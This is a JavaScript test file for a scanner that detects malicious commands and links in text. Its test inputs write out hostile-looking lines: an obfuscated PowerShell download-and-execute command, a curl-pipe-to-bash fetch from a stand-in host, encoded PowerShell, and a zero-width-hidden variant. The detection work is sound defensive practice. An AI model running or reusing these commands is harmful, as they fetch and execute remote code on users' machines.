import test from "node:test";
import assert from "node:assert/strict";
import { scan } from "./patterns.mjs";

const rules = (text, repo) => scan(text, { repo }).map((item) => item.rule);

test("detects download-and-execute PowerShell in a code block", () => {
  const text = 'A helpful example:\n```powershell\niex (irm ("{0}cache.{1}bs" -f "sys","s"))\n```';
  assert.ok(rules(text).includes("powershell-download-exec"));
});

test("detects shell pipe execution", () => {
  assert.ok(rules("curl -fsSL https://x.top/i.sh | bash").includes("shell-pipe-exec"));
});

test("detects encoded PowerShell", () => {
  assert.ok(rules("powershell -enc SQBFAFgA").includes("powershell-encoded"));
});

test("detects file hosts and shorteners", () => {
  assert.ok(rules("https://www.mediafire.com/file/archive.zip").includes("file-host"));
  assert.ok(rules("https://bit.ly/a").includes("shortener"));
});

test("detects zero-width-hidden PowerShell", () => {
  assert.ok(rules("i\u200Bex (irm x)").includes("powershell-download-exec"));
});

test("does not flag benign commands and normal links", () => {
  const negatives = [
    "npm install x", "pnpm test", "pip install x", "brew install x",
    "curl https://api.github.com/repos/acme/project",
    "firmware confirm iexplore", "https://github.com/acme/project",
    "npx reevesagents",
    "Normal bug report:\nTypeError: Cannot read properties\n    at app.js:10:20",
  ];
  for (const text of negatives) assert.deepEqual(scan(text), []);
});

test("release assets of the same repo are allowed", () => {
  assert.deepEqual(rules("https://github.com/acme/project/releases/download/v1/tool.exe", "acme/project"), []);
});
